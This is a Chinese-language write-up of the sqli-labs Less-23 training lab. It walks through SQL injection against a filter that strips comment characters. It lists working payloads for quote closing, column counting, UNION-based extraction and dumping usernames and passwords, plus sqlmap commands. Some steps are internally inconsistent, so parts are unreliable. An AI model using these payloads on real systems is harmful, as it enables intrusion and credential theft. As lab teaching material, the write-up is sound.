---
title: Sqli-labs Less-23 Writeup
date: 2026-12-03
categories: 渗透测试
tags: [Sqli-labs, SQL注入, Web, WAF绕过, 联合查询]
---
## 一、 漏洞概述
- **关卡**：Less-23
- **漏洞类型**：过滤注释符的 GET 型联合查询注入（Comment Filtered GET SQL Injection）
- **注入点**：GET 参数 `id`
- **闭合方式**：单引号 `'`
- **过滤机制**：后端使用了正则表达式过滤，将输入中的 `#` 和 `--` 直接替换为空。

## 二、 渗透测试过程

### 1. 探测注入点与过滤机制
输入 `?id=1`，页面正常回显。
输入 `?id=1'`，页面报错，且暴露了后端 SQL 语句：
`SELECT * FROM users WHERE id='1'' LIMIT 0,1`

尝试使用常规注释符闭合：
- `?id=1' #` （报错，`#` 失效）
- `?id=1' --+` （报错，`--` 被过滤）

此时我们无法将 `' LIMIT 0,1` 注释掉，必须想办法让整个语句在语法上成立。

### 2. 闭合与补齐语法（核心思路）
既然无法截断，我们就把后端的单引号给闭合掉。
后端语句是：`SELECT * FROM users WHERE id='$id' LIMIT 0,1`
如果输入 `?id=1' and '1'='1`，拼接后变成：
`SELECT * FROM users WHERE id='1' and '1'='1' LIMIT 0,1`
*(输入的 `1'` 闭合了前面的 id，后面的 `'1'='1` 刚好把原语句末尾的单引号给闭合了，逻辑为真！)*

测试：
- `?id=1' and '1'='1` （页面正常）
- `?id=1' and '1'='2` （页面无回显）

### 3. 确定字段数量
利用 `ORDER BY` 判断字段数，同样需要补齐尾部。
- **Payload**：`?id=1' order by 3 and '1'='1`
- **结果**：`order by 3` 正常，`order by 4` 报错。确认字段数为 **3**。

### 4. 联合查询获取数据
使用 `UNION SELECT`，并将前面的 id 置为不存在的 `-1`，尾部依然用 `and '1'='1` 补齐。

- **Payload (获取库名)**：
  ```sql
  ?id=-1' union select 1,2,database() and '1'='1
```

结果：页面成功回显数据库名 security。
(注：这里 database() and '1'='1' 在 MySQL 中会返回 0。如果回显异常，可以使用 || '1 替代 and '1'='1，或者用 union select 1,2,concat(database(),'') and '1'='1)。

· Payload (获取表名，更稳妥的闭合)：
  将条件写在 WHERE 最后，确保逻辑正常：
  ```sql
  ?id=-1' union select 1,2,group_concat(table_name) from information_schema.tables where table_schema='security' and '1'='1
  ```

## 三、 自动化利用 (SQLMap)

针对这种过滤了注释符的关卡，SQLMap 默认的语法可能会失效，通常需要结合 --tamper 脚本，或手动指定 --prefix 和 --suffix。

```bash
# 使用 -r 指定请求文件，并尝试使用 space2comment 等 tamper 脚本
sqlmap -r less23.txt --batch --current-db

# 如果跑不出，可以尝试手动指定前后缀（Prefix 和 Suffix）
sqlmap -r less23.txt --prefix="'" --suffix="and '1'='1" --batch --current-db
```

##四、 通关 Payload 汇总

测试目的 Payload (GET 请求) 说明
测试闭合 ?id=1' and '1'='1 页面正常
判断字段数 ?id=1' order by 3 and '1'='1 确认字段数为 3
获取库名 ?id=-1' union select 1,2,database() and '1'='1 绕过注释符
获取表名 ?id=-1' union select 1,2,group_concat(table_name) from information_schema.tables where table_schema='security' and '1'='1 尾部补齐单引号
获取密码 ?id=-1' union select 1,2,group_concat(username,0x3a,password) from users where '1'='1 获取凭证
